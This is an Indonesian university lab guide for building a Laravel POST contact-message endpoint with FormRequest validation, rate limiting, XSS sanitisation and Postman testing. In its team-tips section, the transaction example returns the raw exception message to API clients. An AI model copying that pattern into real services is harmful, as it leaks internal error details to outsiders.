# PANDUAN PRAKTIKUM PEMROGRAMAN WEB 2 - LATIHAN 5B
## Membangun RESTful API — POST Endpoint, FormRequest Validation & Sanitasi Data
### Studi Kasus: Website Portofolio Mahasiswa (Endpoint Pengiriman Pesan Kontak)

---

> **Konteks Milestone:**
> Pada milestone sebelumnya (**BE-2a / Latihan 5a**), kamu telah berhasil membangun 6 endpoint `GET` untuk menyajikan data profil, skill, proyek, pengalaman, dan sertifikat secara publik.
> 
> **Tantangan Baru:** Website portofoliomu membutuhkan fitur interaktif dua arah di mana calon klien, recruiter, atau pengunjung dapat mengirimkan pesan melalui formulir kontak (*Contact Form*).
> Di milestone ini, kamu akan membangun endpoint `POST /api/portfolio/messages` lengkap dengan **lapisan validasi data ketat (*Form Request Validation*)**, **proteksi serangan injeksi/spam (*Rate Limiting*)**, serta **penanganan kode status HTTP standar industri (`201 Created` dan `422 Unprocessable Entity`)**.
>
> **Posisi Milestone ini:**
> ```
> FE-1 s/d FE-3 (Frontend Tailwind) ✅
>          ↓
> BE-1a & BE-1b (Setup Laravel, MySQL, Model, Seeder) ✅
>          ↓
> BE-2a (RESTful API — GET Endpoints) ✅
>          ↓
> BE-2b (RESTful API — POST & Validasi) ← KAMU DI SINI
>          ↓
> INT-1 (Integrasi Fetch API ke Tampilan Frontend Tailwind)
> ```

---

| Info Tugas | Keterangan |
| :--- | :--- |
| **Kode Latihan** | **Latihan 5b (BE-2b)** |
| **Nama Branch Git & Tab Spreadsheet** | **`Lat-5b_RestAPI_POST`** |
| **Topik Utama** | HTTP POST Method, Form Request Validation, HTTP Status Codes (201 & 422), API Rate Limiting, Mass Assignment Security |
| **Framework & Database** | **Laravel 10 / 11 + MySQL** (PHP 8.2 s/d 8.4) |
| **Output yang Dikumpulkan** | Endpoint `POST /api/portfolio/messages` aktif dengan FormRequest khusus, respons JSON sukses `201 Created`, respons JSON validasi gagal `422 Unprocessable Entity`, dan bukti pengujian Postman di branch `Lat-5b_RestAPI_POST` |
| **Prasyarat** | Telah menyelesaikan dan lulus Latihan 5a (tabel `messages` dari Latihan 4b sudah siap di database) |

---

## 🎯 Tujuan Pembelajaran

Setelah menyelesaikan milestone ini, kamu diharapkan mampu:
1. Memahami perbedaan fundamental perlakuan request **HTTP GET (Idempoten/Read-Only)** vs **HTTP POST (Mutasi/Write)**.
2. Memisahkan logika validasi data dari controller menggunakan kelas **Laravel Form Request** (`StoreMessageRequest`).
3. Menerapkan aturan validasi yang aman (*rules*): format email, panjang karakter string, dan pencegahan input kosong.
4. Menghasilkan pesan kesalahan kustom (*custom validation messages*) dalam Bahasa Indonesia yang ramah pengguna.
5. Memahami dan mengimplementasikan kode status HTTP yang tepat: **`201 Created`** saat berhasil menyimpan, dan **`422 Unprocessable Entity`** saat data input tidak valid.
6. Menerapkan proteksi keamanan **API Rate Limiting (*Throttle*)** untuk melindungi server dari serangan spam bot.
7. Menguji skenario *Happy Path* (positif) dan *Unhappy Path* (negatif) menggunakan **Postman / Thunder Client**.

---

## 📚 REFERENSI BELAJAR

| Prioritas | Judul Artikel | Tautan | Bahasa |
| :---: | :--- | :--- | :---: |
| ⭐ Utama | Dokumentasi Resmi: Laravel Validation | https://laravel.com/docs/validation | EN |
| ⭐ Utama | Dokumentasi Resmi: Laravel Form Request Validation | https://laravel.com/docs/validation#form-request-validation | EN |
| ⭐ Utama | Dokumentasi Resmi: Laravel Routing (Rate Limiting) | https://laravel.com/docs/routing#rate-limiting | EN |
| 📖 Bacaan | Validasi Data di Laravel Modern (SantriKoding) | https://santrikoding.com/tutorial-laravel-11-form-request-validation | 🇮🇩 ID |
| 📖 Bacaan | Memahami HTTP Status Code Lengkap (Petani Kode) | https://www.petanikode.com/http-status-code/ | 🇮🇩 ID |
| 📖 Bacaan | Mencegah Mass Assignment Vulnerability di Laravel | https://www.duniailkom.com/tutorial-laravel-mass-assignment/ | 🇮🇩 ID |

---

## BAGIAN A: FONDASI KONSEP — HTTP POST & VALIDASI DATA

Sebelum menulis kode, pahami siklus hidup (*lifecycle*) bagaimana data dari pengunjung diproses dan diamankan oleh server:

### 1. Alur Pemrosesan Request POST

```
[ Klien / Postman / Frontend ]
          │  HTTP POST /api/portfolio/messages
          │  Payload JSON: { sender_name, sender_email, subject, body }
          ▼
[ Laravel Routing & Middleware ] ──► Cek Throttle (Maks 5 pesan / menit)
          ▼
[ Form Request (StoreMessageRequest) ]
          ├─► Validasi GAGAL? ──► Stop! Otomatis lempar HTTP 422 Unprocessable Entity
          ▼
[ PortfolioController@storeMessage ] (Hanya dieksekusi jika lolos validasi)
          ▼
[ Eloquent Model (Message::create) ] ──► Insert ke tabel `messages` MySQL
          ▼
[ Klien Menerima Respons ] ◄── HTTP 201 Created + JSON Data
```

---

### 2. Anatomi Perbedaan HTTP Status 201 vs 200 vs 422

Pemilihan kode status HTTP yang tepat adalah tanda mutlak developer profesional:

| Status Code | Nama Standar | Kapan Digunakan? | Contoh Kasus |
|:---:|:---|:---|:---|
| **`200 OK`** | Standard Success | Request berhasil membaca data (`GET`) atau mengupdate data (`PUT/PATCH`). | `GET /api/portfolio/projects` |
| **`201 Created`** | Resource Created | Request `POST` berhasil membuat dan menyimpan data entitas baru ke basis data. | `POST /api/portfolio/messages` sukses |
| **`400 Bad Request`** | Client Error | Format sintaks request rusak (misal: JSON tidak valid/salah tanda kurung). | Payload bukan format JSON valid |
| **`422 Unprocessable Entity`** | Validation Error | Sintaks JSON benar, tetapi **isi datanya melanggar aturan bisnis** (email salah format, nama kosong, dll). | Email tidak pakai `@`, pesan < 10 huruf |
| **`429 Too Many Requests`** | Rate Limit Exceeded | Klien mengirimkan request terlalu banyak dalam waktu singkat (spamming). | Mengirim 10 pesan dalam 10 detik |

---

### 3. Mengapa Menggunakan Form Request? (Single Responsibility Principle)

Dalam membangun controller, terdapat dua mazhab:
* **Cara Pemula (Fat Controller):** Menulis aturan validasi `$request->validate([...])` langsung di dalam method controller. Jika aturan validasi memiliki 20 baris, controller menjadi gemuk, kotor, dan sulit diuji.
* **Standar Industri (Slim Controller + Form Request):** Memindahkan seluruh logika validasi dan pesan error ke kelas mandiri (*Form Request*). Controller hanya bertugas menerima data bersih yang **dijamin 100% valid**.

---

## BAGIAN B: MEMBUAT FORM REQUEST VALIDATION

Kita akan membuat satu kelas Form Request khusus bernama `StoreMessageRequest`.

### Langkah 1: Generate Kelas Form Request via Artisan

Jalankan perintah Artisan berikut di terminal root proyekmu:

```bash
php artisan make:request StoreMessageRequest
```

Perintah ini akan membuat berkas baru di: `app/Http/Requests/StoreMessageRequest.php`.

---

### Langkah 2: Mengisi Aturan Validasi & Pesan Kustom

Buka file `app/Http/Requests/StoreMessageRequest.php` dan **timpa seluruh isinya** dengan kode berikut:

```php
<?php

namespace App\Http\Requests;

use Illuminate\Contracts\Validation\Validator;
use Illuminate\Foundation\Http\FormRequest;
use Illuminate\Http\Exceptions\HttpResponseException;

class StoreMessageRequest extends FormRequest
{
    /**
     * Tentukan apakah pengguna memiliki hak akses (otorisasi) untuk request ini.
     * Karena form kontak ini bersifat PUBLIK (siapa saja boleh mengirim pesan),
     * kita wajib mengembalikan nilai TRUE.
     */
    public function authorize(): bool
    {
        return true;
    }

    /**
     * Aturan validasi data yang wajib dipatuhi oleh input pengunjung.
     *
     * @return array<string, \Illuminate\Contracts\Validation\ValidationRule|array<mixed>|string>
     */
    public function rules(): array
    {
        return [
            'sender_name'  => ['required', 'string', 'min:3', 'max:100'],
            'sender_email' => ['required', 'email:rfc,dns', 'max:255'],
            'subject'      => ['required', 'string', 'min:3', 'max:150'],
            'body'         => ['required', 'string', 'min:10', 'max:2000'],
        ];
    }

    /**
     * Pesan kesalahan khusus dalam Bahasa Indonesia yang ramah pengguna.
     */
    public function messages(): array
    {
        return [
            'sender_name.required'  => 'Nama pengirim wajib diisi.',
            'sender_name.min'       => 'Nama pengirim minimal terdiri dari :min karakter.',
            'sender_name.max'       => 'Nama pengirim maksimal :max karakter.',
            'sender_email.required' => 'Alamat email pengirim wajib diisi.',
            'sender_email.email'    => 'Format alamat email tidak valid.',
            'subject.required'      => 'Subjek pesan wajib diisi.',
            'subject.min'           => 'Subjek pesan minimal terdiri dari :min karakter.',
            'body.required'         => 'Isi pesan wajib diisi.',
            'body.min'              => 'Isi pesan terlalu pendek, minimal :min karakter agar maksud pesan jelas.',
            'body.max'              => 'Isi pesan melebihi batas maksimal (:max karakter).',
        ];
    }

    /**
     * Memastikan respon error validasi SELALU berformat JSON (HTTP 422),
     * bahkan jika klien lupa menyertakan header 'Accept: application/json'.
     */
    protected function failedValidation(Validator $validator)
    {
        throw new HttpResponseException(response()->json([
            'status'  => 'error',
            'message' => 'Validasi data gagal. Silakan periksa kembali form isian Anda.',
            'errors'  => $validator->errors(),
        ], 422));
    }
}
```

> [!TIP]
> **Trik Pro Industri: Validasi `email:rfc,dns`**
> Aturan bawaan `'email'` standar hanya mengecek keberadaan tanda `@`. Dengan menambahkan parameter `:rfc,dns`, Laravel akan memeriksa apakah domain email pengirim (misal: `@gmail.com` atau `@kemdikbud.go.id`) benar-benar memiliki DNS Record aktif di internet. Ini mencegah spam email fiktif seperti `test@domainngawur12345.xyz`.

---

> ### 🛑 GATE CHECKPOINT 1: Verifikasi Kelas Form Request
> Sebelum menghubungkannya ke Controller (Bagian C), pastikan kelas `StoreMessageRequest` bebas dari kesalahan sintaks:
>
> | No | Komponen Uji | Perintah / Cara Cek | Indikator Lolos (Lampu Hijau 🟢) | Solusi Jika Gagal (Lampu Merah 🔴) |
> |:--:|:---|:---|:---|:---|
> | 1 | Keberadaan Berkas | Cek folder `app/Http/Requests/` | File `StoreMessageRequest.php` ada | Jalankan `php artisan make:request StoreMessageRequest` |
> | 2 | Cek Sintaks PHP | `php -l app/Http/Requests/StoreMessageRequest.php` | Muncul: `No syntax errors detected in ...` | Periksa kurung kurawal atau koma array yang kurang |
> | 3 | Otorisasi Publik | Baris method `authorize()` | Mengembalikan nilai `return true;` | Jangan biarkan bernilai `false`, karena akan memicu HTTP 403 Forbidden |
>
> ⛔ **JANGAN LANJUTKAN JIKA METHOD AUTHORIZE MASIH BERNILAI FALSE!**

---

## BAGIAN C: MEMPERBARUI PORTFOLIO CONTROLLER

Kita akan menambahkan method baru bernama `storeMessage()` pada file controller yang sudah ada dari Latihan 5a (`app/Http/Controllers/Api/PortfolioController.php`).

### Langkah 1: Modifikasi Model Message

Pastikan model `app/Models/Message.php` sudah memproteksi mass assignment dengan whitelist `$fillable`. Buka file tersebut dan pastikan isinya seperti berikut:

```php
<?php

namespace App\Models;

use Illuminate\Database\Eloquent\Factories\HasFactory;
use Illuminate\Database\Eloquent\Model;

class Message extends Model
{
    use HasFactory;

    /**
     * Kolom-kolom yang DIIZINKAN untuk diisi secara massal.
     * Kolom 'is_read' SENGAJA tidak dimasukkan ke fillable agar pengunjung
     * tidak bisa memanipulasi status baca pesan dari request HTTP!
     */
    protected $fillable = [
        'sender_name',
        'sender_email',
        'subject',
        'body',
    ];

    /**
     * Type casting atribut model.
     */
    protected $casts = [
        'is_read' => 'boolean',
    ];
}
```

---

### Langkah 2: Tambahkan Method `storeMessage` ke PortfolioController

Buka berkas `app/Http/Controllers/Api/PortfolioController.php`.

1. Tambahkan import model `Message` dan `StoreMessageRequest` di bagian atas berkas:
   ```php
   use App\Http\Requests\StoreMessageRequest;
   use App\Models\Message;
   ```

2. Tambahkan method `storeMessage` berikut di dalam class `PortfolioController`:

```php
    /**
     * POST /api/portfolio/messages
     * Menerima dan memvalidasi pengiriman pesan kontak baru.
     * 
     * @param StoreMessageRequest $request Injeksi Form Request yang otomatis tervalidasi
     * @return JsonResponse
     */
    public function storeMessage(StoreMessageRequest $request): JsonResponse
    {
        // 1. Ambil data yang SUDAH LOLOS validasi (100% aman dan bersih dari field terlarang):
        $validatedData = $request->validated();

        // 2. Sanitasi ekstra: Menghilangkan tag HTML berbahaya untuk mencegah serangan Stored XSS:
        $cleanData = [
            'sender_name'  => strip_tags($validatedData['sender_name']),
            'sender_email' => filter_var($validatedData['sender_email'], FILTER_SANITIZE_EMAIL),
            'subject'      => strip_tags($validatedData['subject']),
            'body'         => strip_tags($validatedData['body']),
        ];

        // 3. Simpan data ke database MySQL melalui Eloquent:
        // Kolom 'is_read' otomatis bernilai false sesuai default migrasi database.
        $message = Message::create($cleanData);

        // 4. Kembalikan respons sukses dengan HTTP Status 201 Created:
        return response()->json([
            'status'  => 'success',
            'message' => 'Pesan Anda berhasil dikirim! Terima kasih telah menghubungi saya.',
            'data'    => [
                'id'           => $message->id,
                'sender_name'  => $message->sender_name,
                'sender_email' => $message->sender_email,
                'subject'      => $message->subject,
                'body'         => $message->body,
                'created_at'   => $message->created_at->isoFormat('D MMMM Y, HH:mm'),
            ],
        ], 201);
    }
```

> [!NOTE]
> Perhatikan parameter method di atas: `StoreMessageRequest $request`.
> Teknik ini disebut **_Method Injection (Dependency Injection)_**. Sebelum kode di dalam kurung kurawal `{ ... }` dijalankan, Laravel akan secara otomatis mengeksekusi method `rules()` di `StoreMessageRequest`. Jika data input tidak lolos, Laravel langsung menghentikan request dan mengembalikan JSON 422!

---

> ### 🛑 GATE CHECKPOINT 2: Verifikasi Controller & Sanitasi Data
> Sebelum mendaftarkan endpoint ke routes (Bagian D), pastikan method controller valid:
>
> | No | Komponen Uji | Perintah / Cara Cek | Indikator Lolos (Lampu Hijau 🟢) | Solusi Jika Gagal (Lampu Merah 🔴) |
> |:--:|:---|:---|:---|:---|
> | 1 | Cek Sintaks Controller | `php -l app/Http/Controllers/Api/PortfolioController.php` | Muncul: `No syntax errors detected` | Periksa penempatan method baru, pastikan berada di dalam kurung kurawal penutup class |
> | 2 | Import FormRequest & Model | Cek baris `use` di bagian atas controller | Terdapat `use App\Http\Requests\StoreMessageRequest;` dan `use App\Models\Message;` | Tambahkan baris import yang kurang |
> | 3 | Status Code HTTP 201 | Cek baris return di `storeMessage` | Menggunakan `response()->json(..., 201)` | Jangan lupa menyertakan angka status `201` pada argumen kedua |
>
> ⛔ **JANGAN LANJUTKAN JIKA RETURN STATUS MASIH DEFAULT (200)!**

---

## BAGIAN D: MENDAFTARKAN ROUTE POST DENGAN RATE LIMITING

Buka berkas `routes/api.php`. Kita akan mendaftarkan rute `POST` baru ke dalam grup rute portofolio yang sudah ada, sekaligus melindunginya dengan **Rate Limiting** bawaan Laravel.

### Modifikasi Berkas `routes/api.php`

Sesuaikan blok `Route::prefix('portfolio')` menjadi seperti berikut:

```php
<?php

use App\Http\Controllers\Api\PortfolioController;
use Illuminate\Support\Facades\Route;

/*
|--------------------------------------------------------------------------
| API Routes — Portofolio Publik
|--------------------------------------------------------------------------
*/

Route::prefix('portfolio')->group(function () {
    // --- 1. Endpoint Publik (READ-ONLY / GET) ---
    Route::get('/profile',            [PortfolioController::class, 'profile']);
    Route::get('/skills',             [PortfolioController::class, 'skills']);
    Route::get('/projects',           [PortfolioController::class, 'projects']);
    Route::get('/projects/{slug}',    [PortfolioController::class, 'projectDetail']);
    Route::get('/experiences',        [PortfolioController::class, 'experiences']);
    Route::get('/certificates',       [PortfolioController::class, 'certificates']);

    // --- 2. Endpoint Publik (MUTATION / POST) ---
    // Diproteksi dengan middleware throttle bawaan: maksimal 5 request per 1 menit per IP address
    // untuk mencegah spam formulir kontak!
    Route::post('/messages', [PortfolioController::class, 'storeMessage'])
        ->middleware('throttle:5,1');
});
```

> [!TIP]
> **Apa Arti Middleware `throttle:5,1`?**
> * Angka pertama (`5`): Jumlah maksimal request yang diizinkan.
> * Angka kedua (`1`): Jangka waktu dalam satuan menit.
> * Jadi, jika ada orang atau skrip bot yang mencoba mengirim pesan lebih dari 5 kali dalam rentang 1 menit dari IP yang sama, Laravel akan langsung menolaknya dengan kode status **`HTTP 429 Too Many Requests`**. Server dan basis datamu aman dari kebanjiran data spam!

---

> ### 🛑 GATE CHECKPOINT 3: Verifikasi Pendaftaran Rute POST di Artisan
> Pastikan sistem routing Laravel telah mengenali rute baru ini:
>
> | No | Komponen Uji | Perintah di Terminal | Indikator Lolos (Lampu Hijau 🟢) | Solusi Jika Gagal (Lampu Merah 🔴) |
> |:--:|:---|:---|:---|:---|
> | 1 | Bersihkan Cache Rute | `php artisan route:clear` | `Route cache cleared successfully.` | Wajib dijalankan agar perubahan terbaca |
> | 2 | Cek Rute POST Aktif | `php artisan route:list --path=api/portfolio/messages` | Muncul baris dengan method **`POST`**, URI **`api/portfolio/messages`**, dan aksi `storeMessage` | Periksa penulisan method di `routes/api.php` |
>
> ⛔ **JANGAN LANJUTKAN KE POSTMAN JIKA METHOD POST BELUM TERDAFTAR!**

---

## BAGIAN E: PENGUJIAN API DENGAN POSTMAN (DUAL-TRACK SCENARIO)

Pengujian endpoint POST **wajib mencakup 2 skenario**: skenario data salah (*Unhappy Path*) dan skenario data benar (*Happy Path*).

> [!IMPORTANT]
> Pastikan server pengembangan lokal sedang aktif di terminal:
> ```bash
> php artisan serve
> # Aktif di: http://127.0.0.1:8000
> ```

---

### Skenario 1: Pengujian Data Gagal / Tidak Valid (Unhappy Path ➔ HTTP 422)

Kita akan menguji apakah pertahanan validasi bekerja saat pengunjung mengirim data yang tidak sesuai aturan.

1. Buka Postman ➔ Klik **New Request**.
2. Set Method: **`POST`**.
3. Masukkan URL: `http://127.0.0.1:8000/api/portfolio/messages`
4. Buka tab **Headers**, tambahkan:
   * Key: `Accept` ➔ Value: `application/json`
5. Buka tab **Body** ➔ Pilih radio button **`raw`** ➔ Pilih format dropdown **`JSON`**.
6. Masukkan payload dengan data yang sengaja dibuat salah:
   ```json
   {
     "sender_name": "Al",
     "sender_email": "bukan-alamat-email",
     "subject": "",
     "body": "pendek"
   }
   ```
7. Klik tombol **Send**.

#### Respons yang Diharapkan (Lampu Hijau 🟢):
* Status Code: **`422 Unprocessable Entity`**
* Body JSON:
  ```json
  {
    "status": "error",
    "message": "Validasi data gagal. Silakan periksa kembali form isian Anda.",
    "errors": {
      "sender_name": [
        "Nama pengirim minimal terdiri dari 3 karakter."
      ],
      "sender_email": [
        "Format alamat email tidak valid."
      ],
      "subject": [
        "Subjek pesan wajib diisi."
      ],
      "body": [
        "Isi pesan terlalu pendek, minimal 10 karakter agar maksud pesan jelas."
      ]
    }
  }
  ```
📸 **Ambil screenshot tampilan Postman ini sebagai BUKTI 1 (Validasi Error 422)!**

---

### Skenario 2: Pengujian Data Berhasil (Happy Path ➔ HTTP 201)

Sekarang kita kirimkan data yang lengkap dan valid:

1. Pada request yang sama di Postman, ubah isi tab **Body (raw JSON)** menjadi:
   ```json
   {
     "sender_name": "Budi Santoso",
     "sender_email": "budi.santoso@perusahaan.com",
     "subject": "Tawaran Wawancara Kerja Web Developer",
     "body": "Halo, kami telah mereview website portofolio Anda dan sangat terkesan dengan proyek-proyek Laravel yang Anda bangun. Apakah ada waktu luang untuk berdiskusi minggu ini?"
   }
   ```
2. Klik tombol **Send**.

#### Respons yang Diharapkan (Lampu Hijau 🟢):
* Status Code: **`201 Created`** (Bukan 200 OK!)
* Body JSON:
  ```json
  {
    "status": "success",
    "message": "Pesan Anda berhasil dikirim! Terima kasih telah menghubungi saya.",
    "data": {
      "id": 1,
      "sender_name": "Budi Santoso",
      "sender_email": "budi.santoso@perusahaan.com",
      "subject": "Tawaran Wawancara Kerja Web Developer",
      "body": "Halo, kami telah mereview website portofolio Anda dan sangat terkesan dengan proyek-proyek Laravel yang Anda bangun. Apakah ada waktu luang untuk berdiskusi minggu ini?",
      "created_at": "9 November 2026, 20:45"
    }
  }
  ```
📸 **Ambil screenshot tampilan Postman ini sebagai BUKTI 2 (Berhasil 201 Created)!**

---

### Skenario 3: Verifikasi Fisik Data di Database MySQL

Buka phpMyAdmin atau TablePlus:
1. Buka database `portofolio_web`.
2. Klik tabel `messages`.
3. Pastikan baris data dari "Budi Santoso" di atas **benar-benar telah tersimpan** dengan kolom `is_read = 0` (false).
📸 **Ambil screenshot tabel database ini sebagai BUKTI 3!**

---

> ### 🛑 GATE CHECKPOINT 4: Verifikasi Hasil Pengujian Dual-Track Postman
> Pastikan pengujian mandirimu telah lolos kriteria berikut sebelum lanjut ke commit git:
>
> | No | Skenario Uji | HTTP Status Code | Ciri Khas Respon | Status Kelulusan |
> |:--:|:---|:---:|:---|:---:|
> | 1 | Input Kosong / Salah Format | `422 Unprocessable Entity` | Muncul key `errors` dengan rincian pesan bahasa Indonesia | [ ] Lolos |
> | 2 | Input Lengkap & Valid | `201 Created` | Muncul key `data` dengan `id` pesan baru dari MySQL | [ ] Lolos |
> | 3 | Pengecekan Database Fisik | - | Data pesan muncul di tabel `messages` phpMyAdmin | [ ] Lolos |
>
> ⛔ **JANGAN LAKUKAN GIT COMMIT JIKA KODE STATUS MASIH MENAMPILKAN 200 OK ATAU 500 ERROR!**

---

## 🧪 PENGUJIAN INTEGRASI KESELURUHAN (HOLISTIC END-TO-END SANITY TEST)

Sebelum melakukan `git commit` dan `git push` ke branch `Lat-5b_RestAPI_POST`, luangkan waktu **5 menit** untuk menjalankan 5 langkah audit pra-terbang menyeluruh berikut:

```
                  ALUR AUDIT PENGUJIAN KESELURUHAN (LAT-5B)
[1. FormRequest Lint] ──► [2. Route Throttle] ──► [3. Negative 422] ──► [4. Positive 201] ──► [5. Git Security]
     Sintaks Bersih          Middleware Siap       Pesan Validasi          Insert MySQL          .env Protected
```

### Prosedur 5 Langkah Audit Pra-Terbang:

#### Langkah 1: Audit Integritas Berkas Validasi & Model
Jalankan pengecekan linter pada berkas yang dimodifikasi:
```bash
php -l app/Http/Requests/StoreMessageRequest.php
php -l app/Http/Controllers/Api/PortfolioController.php
php -l app/Models/Message.php
```
* **Kondisi Lolos 🟢:** Ketiga berkas menghasilkan: `No syntax errors detected`.

#### Langkah 2: Audit Rute & Throttle Limiter
Periksa konfigurasi rute di terminal:
```bash
php artisan route:list --path=api/portfolio/messages
```
* **Kondisi Lolos 🟢:** Method terdaftar adalah `POST` dan middleware memuat `throttle:5,1`.

#### Langkah 3: Uji Negatif Otomatis via Terminal (cURL / PowerShell)
Uji apakah validasi menolak input kosong tanpa melalui GUI Postman:
```bash
# Windows PowerShell:
Invoke-RestMethod -Uri "http://127.0.0.1:8000/api/portfolio/messages" -Method Post -Headers @{"Accept"="application/json"} -ContentType "application/json" -Body '{}' -SkipHttpErrorCheck
```
* **Kondisi Lolos 🟢:** Mengembalikan respon JSON dengan status `error` dan daftar pesan validasi field yang hilang.

#### Langkah 4: Audit Verifikasi Database via Tinker
Hitung pesan yang berhasil masuk:
```bash
php artisan tinker --execute="echo 'Total Pesan Masuk: ' . App\Models\Message::count() . ' | Pesan Terakhir: ' . App\Models\Message::latest()->first()?->sender_name;"
```
* **Kondisi Lolos 🟢:** Menampilkan minimal 1 pesan dengan nama pengirim yang tadi diuji.

#### Langkah 5: Audit Keamanan Git & Branching
Jalankan di terminal:
```bash
git status
```
* **Kondisi Lolos 🟢:** Branch aktif adalah `Lat-5b_RestAPI_POST` dan berkas `.env` **TIDAK PERNAH** muncul dalam status git.

---

## BAGIAN F: UPLOAD KE GITHUB (GIT FEATURE BRANCHING)

Ikuti langkah-langkah Git standar industri berikut untuk mengunggah pekerjaanmu:

```bash
# 1. Pastikan berada di root folder proyek Laravel:
cd C:\xampp\htdocs\portofolio-web  # (atau C:\laragon\www\portofolio-web)

# 2. Buat branch baru untuk Latihan 5b dan langsung berpindah ke dalamnya:
git checkout -b Lat-5b_RestAPI_POST

# 3. Masukkan seluruh file baru dan perubahan ke staging area:
git add .

# 4. Buat commit dengan pesan profesional:
git commit -m "feat: implementasi POST /api/portfolio/messages dengan FormRequest validasi dan HTTP 201"

# 5. Push branch ini ke GitHub publik kamu:
git push -u origin Lat-5b_RestAPI_POST
```

> [!CAUTION]
> **PERINGATAN SAKRAL VISIBILITAS REPOSITORY:**
> - Repository GitHub kamu **WAJIB PUBLIC**.
> - Jika di-set *Private*, dosen dan asisten praktikum akan menemui error `404 Not Found`, sehingga tugas **otomatis bernilai 0**.

---

## 📦 ATURAN PENGUMPULAN KE SPREADSHEET KELAS

Buka Google Spreadsheet pengumpulan tugas (**Website Portfolio**):
1. Pilih tab: **`Lat-5b_RestAPI_POST`** (atau tab `Lat-5` kolom Latihan 5b).
2. Cari baris sesuai **NPM** dan **Nama** kamu.
3. Isi dua kolom pengumpulan berikut:
   - **`Link Github`:** `https://github.com/[username]/[repo]`
   - **`Link Branch Repo (Lat-5b_RestAPI_POST)`:** `https://github.com/[username]/[repo]/tree/Lat-5b_RestAPI_POST`

---

## ✅ CHECKLIST EVALUASI MANDIRI MAHASISWA

Gunakan tabel 4 kolom ini untuk memeriksa kelengkapan pekerjaanmu **sebelum mengumpulkan**.  
Tabel ini digunakan langsung oleh dosen dan asisten praktikum dalam memberikan penilaian (Skala 100 Poin).

### A. Arsitektur FormRequest & Validasi (25 Poin)

| No | Komponen Evaluasi | Kondisi Ideal | Ceklis |
|:--:|:---|:---|:---:|
| 1 | **Keberadaan Kelas FormRequest** | Berkas `app/Http/Requests/StoreMessageRequest.php` ada dan mewarisi `FormRequest` | [ ] |
| 2 | **Otorisasi Publik Benar** | Method `authorize()` mengembalikan nilai `true` | [ ] |
| 3 | **Aturan Validasi Lengkap** | Menerapkan aturan `required`, format `email`, batasan panjang `min` dan `max` pada keempat field | [ ] |
| 4 | **Pesan Error Bahasa Indonesia** | Method `messages()` memuat pesan kustom yang jelas dan informatif untuk setiap kegagalan validasi | [ ] |
| 5 | **Format Respon Gagal JSON 422** | Method `failedValidation()` di-override untuk memastikan respon selalu JSON bertaraf HTTP 422 | [ ] |

### B. Implementasi Endpoint & Controller (30 Poin)

| No | Komponen Evaluasi | Kondisi Ideal | Ceklis |
|:--:|:---|:---|:---|:---:|
| 6 | **Pendaftaran Rute POST** | Rute `POST /api/portfolio/messages` terdaftar di `routes/api.php` di dalam grup `portfolio` | [ ] |
| 7 | **Penerapan Rate Limiting** | Rute diproteksi oleh middleware `throttle:5,1` untuk mencegah spamming formulir | [ ] |
| 8 | **Method Injection di Controller** | Method `storeMessage` menggunakan type-hint `StoreMessageRequest $request` | [ ] |
| 9 | **Sanitasi Anti-XSS** | Input dibersihkan menggunakan `strip_tags()` sebelum disimpan ke database | [ ] |
| 10 | **Pengembalian HTTP Status 201** | Respon sukses secara eksplisit mengembalikan status `201 Created` (bukan default 200) | [ ] |
| 11 | **Proteksi Kolom `is_read`** | Atribut `$fillable` di model `Message` hanya memuat 4 kolom, tidak menyertakan `is_read` | [ ] |

### C. Pengujian API di Postman & Bukti Dokumentasi (25 Poin)

| No | Komponen Evaluasi | Kondisi Ideal | Ceklis |
|:--:|:---|:---|:---:|
| 12 | **Uji Kasus Negatif (HTTP 422)** | Postman membuktikan kiriman input kosong/salah menghasilkan status `422 Unprocessable Entity` | [ ] |
| 13 | **Uji Kasus Positif (HTTP 201)** | Postman membuktikan kiriman data lengkap menghasilkan status `201 Created` dan memuat objek pesan baru | [ ] |
| 14 | **Screenshot Postman di README** | File `README.md` memuat screenshot pengujian Postman untuk respon 422 dan 201 | [ ] |
| 15 | **Screenshot Database di README** | File `README.md` memuat screenshot baris data baru yang masuk ke tabel `messages` MySQL | [ ] |
| 16 | **Format Tanggal Ramah Pembaca** | Key `created_at` pada respon sukses diformat menggunakan Carbon menjadi format tanggal terbaca | [ ] |

### D. Version Control, Keamanan & Aturan Branch (20 Poin)

| No | Komponen Evaluasi | Kondisi Ideal | Ceklis |
|:--:|:---|:---|:---:|
| 17 | **Visibilitas Repository PUBLIC** | Repositori GitHub dapat diakses publik tanpa login/undangan (bukan private) | [ ] |
| 18 | **Nama Branch Sesuai Standar** | Seluruh kode latihan ini berada di branch persis bernama **`Lat-5b_RestAPI_POST`** | [ ] |
| 19 | **Zero Secret Leak (.env Aman)** | File `.env` **TIDAK ADA** di repositori GitHub (hanya `.env.example` yang terunggah) | [ ] |
| 20 | **Riwayat Commit Rapi** | Terdapat commit Git dengan pesan deskriptif yang mencerminkan milestone Latihan 5b | [ ] |

---

## 💡 TIPS KOLABORASI TIM: MUTASI DATA POST & TRANSAKSI PADA CLOUD DATABASE

Ketika kalian membangun endpoint POST untuk **Tugas Kelompok** yang terhubung ke Cloud Database online, mutasi data tidak sesederhana menyimpan satu baris di localhost. Terapkan 2 prinsip kritis industri ini:

1. **Wajib Membungkus Operasi Multi-Tabel dalam `DB::transaction()`:**
   * Di tugas kelompok, aksi POST pengguna sering memodifikasi lebih dari satu tabel (misal: tambah pesanan ➔ tambah item pesanan ➔ potong stok barang ➔ catat mutasi saldo).
   * Jika koneksi internet ke Cloud Database putus saat memotong stok, transaksi pesanan kalian akan **korup** (pesanan tercatat tapi stok tidak berkurang).
   * **Solusi Wajib:**
     ```php
     use Illuminate\Support\Facades\DB;

     DB::beginTransaction();
     try {
         $order = Order::create($request->validated());
         $order->items()->createMany($itemsData);
         $product->decrement('stock', $qty);

         DB::commit(); // Semua sukses -> simpan permanen
         return response()->json(['status' => 'success', 'data' => $order], 201);
     } catch (\Throwable $e) {
         DB::rollBack(); // Ada satu saja yang gagal -> batalkan semua!
         return response()->json([
             'status' => 'error',
             'message' => 'Transaksi gagal diproses: ' . $e->getMessage()
         ], 500);
     }
     ```

2. **Penanganan Timeout Request Jaringan Cloud:**
   * Menulis data ke Cloud Database membutuhkan waktu beberapa ratus milidetik lebih lama dibanding localhost.
   * Pastikan endpoint POST kalian tidak menjalankan proses berat yang memblokir request (seperti mengirim email konfirmasi secara sinkron di tengah kueri). Utamakan simpan transaksi database terlebih dahulu sebelum memanggil layanan pihak ketiga.

---

## 🔬 BEDAH TEKNIS FITUR, METHOD & PERINTAH ARTISAN (DEEP-DIVE REFERENCE)

